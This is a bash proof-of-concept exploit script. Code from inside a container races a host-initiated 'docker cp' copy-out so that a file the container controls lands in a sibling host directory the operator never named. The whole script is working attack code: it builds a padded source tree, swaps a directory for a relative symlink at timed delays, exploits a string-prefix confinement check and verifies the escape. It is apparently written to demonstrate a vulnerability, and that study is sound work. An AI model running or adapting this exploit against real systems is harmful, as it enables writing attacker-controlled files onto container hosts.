#!/usr/bin/env bash
#
# Proof of concept: a process inside a running container can race a
# host-initiated `docker cp <container>:<path> <host-dest>` copy-out so that a
# container-controlled file is written into a *sibling* host directory that the
# operator never named.
#
# The escape combines two upstream behaviours:
#
#   1. Confinement-by-prefix.  The host-side tar extractor decides whether a
#      symlink target stays inside the chosen destination with a raw string
#      prefix test.  A neighbour directory whose name merely *starts with* the
#      destination name (here "pulled" vs "pulled2") therefore slips past the
#      check, because "pulled2" has "pulled" as a literal prefix.
#
#   2. Build-by-walking-the-live-tree.  The daemon produces the copy-out tar by
#      walking the container's live filesystem.  If a path component is swapped
#      from a real directory into a symlink while that walk is in flight, the
#      emitted tar can contain the symlink entry *and* the file entries that sit
#      logically beneath it.  On extraction those files are written through the
#      symlink, landing in the sibling directory.
#
# The script schedules the swap a configurable number of milliseconds after the
# copy starts and sweeps a range of delays until one wins the race.
#
set -euo pipefail

# --- configuration -----------------------------------------------------------

container="copyout-escape-poc-$$"
image="${IMAGE:-alpine:3.21}"

# Host side: a parent directory that holds both the requested destination and
# its prefix-sharing neighbour.
work_root="${WORK_ROOT:-/tmp/copyout-escape-poc-$$}"

dst_name="pulled"          # the directory the operator actually copies into
sibling_name="pulled2"     # neighbour; note "pulled" is a raw prefix of it
requested_dst="${work_root}/${dst_name}"
sibling_dst="${work_root}/${sibling_name}"

attempts_log="${work_root}/attempts.log"
cp_stdout="${work_root}/docker-cp.stdout"
cp_stderr="${work_root}/docker-cp.stderr"

# Container side: `docker cp <c>:/tmp/${src_name} ${requested_dst}` lands the
# tree at "${requested_dst}/${src_name}/...", so the relative symlink needs to
# climb three levels to reach the work root and then step into the sibling.
src_name="loot"
src_root="/tmp/${src_name}"
race_dir="${src_root}/payload"
race_leaf="zztarget"               # sorts last, so the walk reaches it last
link_target="../../../${sibling_name}"
marker_text="written-by-the-container-not-the-operator"
pad_count="${PAD_COUNT:-12000}"    # padding entries widen the race window

# Delays (seconds) tried in order until the swap lands inside the race window.
delays=(
  0.010 0.025 0.050 0.075 0.100 0.150 0.200 0.300 0.400 0.550
  0.700 0.900 1.100 1.400 1.800 2.200 2.800 3.500 4.500 5.500
)

# --- lifecycle ---------------------------------------------------------------

cleanup() {
  docker rm -f "$container" >/dev/null 2>&1 || true
}
trap cleanup EXIT

reset_host_dirs() {
  rm -rf "$requested_dst" "$sibling_dst"
  mkdir -p "$requested_dst" "$sibling_dst"
}

# Build the malicious source tree once inside a throwaway container.
#   * ${pad_count} alphabetically-early padding files keep the daemon's tar
#     walker busy so the swap has time to land before it reaches the leaf;
#   * the marker lives at /${sibling_name}/marker so the symlink (which resolves
#     to that path inside the container) feeds it into the copy-out tar.
build_payload() {
  docker run -d --name "$container" "$image" sleep 600 >/dev/null
  docker exec \
    -e SRC_ROOT="$src_root" \
    -e RACE_DIR="$race_dir" \
    -e RACE_LEAF="$race_leaf" \
    -e SIBLING_NAME="$sibling_name" \
    -e MARKER_TEXT="$marker_text" \
    -e PAD_COUNT="$pad_count" \
    "$container" sh -lc '
      set -e
      rm -rf "$SRC_ROOT" "/$SIBLING_NAME"
      mkdir -p "$RACE_DIR" "/$SIBLING_NAME"
      printf "%s\n" "$MARKER_TEXT" > "/$SIBLING_NAME/marker"
      i=0
      while [ "$i" -lt "$PAD_COUNT" ]; do
        printf "padding-%06d-%0128d\n" "$i" 0 \
          > "$RACE_DIR/f$(printf "%06d" "$i")"
        i=$((i + 1))
      done
      mkdir -p "$RACE_DIR/$RACE_LEAF"
    '
}

# One race round at a given delay. Returns success when the marker shows up in
# the sibling directory, i.e. outside the requested destination.
attempt() {
  local delay="$1"
  reset_host_dirs
  : > "$cp_stdout"
  : > "$cp_stderr"

  # Put the raced path back to a plain directory before this round.
  docker exec \
    -e RACE_DIR="$race_dir" -e RACE_LEAF="$race_leaf" \
    "$container" sh -lc 'rm -rf "$RACE_DIR/$RACE_LEAF" /tmp/swapped; mkdir -p "$RACE_DIR/$RACE_LEAF"'

  # Schedule the directory -> symlink swap "delay" seconds from now.
  docker exec -d \
    -e RACE_DIR="$race_dir" -e RACE_LEAF="$race_leaf" \
    -e LINK_TARGET="$link_target" -e DELAY="$delay" \
    "$container" sh -lc \
    'sleep "$DELAY"; rm -rf "$RACE_DIR/$RACE_LEAF"; ln -s "$LINK_TARGET" "$RACE_DIR/$RACE_LEAF"; touch /tmp/swapped'

  # The operator's copy-out runs the host-side extraction.
  set +e
  docker cp "$container:$src_root" "$requested_dst" >"$cp_stdout" 2>"$cp_stderr"
  local status=$?
  set -e

  local escaped="no"
  [ -f "$sibling_dst/marker" ] && escaped="yes"

  local link="(none)"
  local probe
  for probe in \
    "$requested_dst/$src_name/payload/$race_leaf" \
    "$requested_dst/payload/$race_leaf"; do
    if [ -L "$probe" ]; then
      link="$(readlink "$probe")"
      break
    elif [ -d "$probe" ]; then
      link="(directory)"
    fi
  done

  printf 'delay=%-6s cp_status=%s escaped=%s link=%s\n' \
    "$delay" "$status" "$escaped" "$link" | tee -a "$attempts_log"
  [ "$escaped" = "yes" ]
}

# --- run ---------------------------------------------------------------------

rm -rf "$work_root"
mkdir -p "$work_root"

echo "[*] image            : $image"
echo "[*] work root        : $work_root"
echo "[*] requested dest   : $requested_dst"
echo "[*] sibling (escape) : $sibling_dst"
echo "[*] building payload (${pad_count} padding files)..."
build_payload

success="no"
for delay in "${delays[@]}"; do
  if attempt "$delay"; then
    success="yes"
    break
  fi
done

echo
echo "success=${success}"
echo "requested_destination=${requested_dst}"
echo "escape_marker_path=${sibling_dst}/marker"

if [ "$success" = "yes" ]; then
  echo "escape_marker_value=$(cat "$sibling_dst/marker")"
  for probe in \
    "$requested_dst/$src_name/payload/$race_leaf" \
    "$requested_dst/payload/$race_leaf"; do
    if [ -L "$probe" ]; then
      echo "observed_symlink=${probe} -> $(readlink "$probe")"
      break
    fi
  done
  echo "docker_cp_stdout=${cp_stdout}"
  echo "docker_cp_stderr=${cp_stderr}"
else
  echo "attempts_log=${attempts_log}"
  echo "--- last docker cp stderr ---"
  tail -n 20 "$cp_stderr" 2>/dev/null || true
  echo "--- end ---"
  exit 1
fi
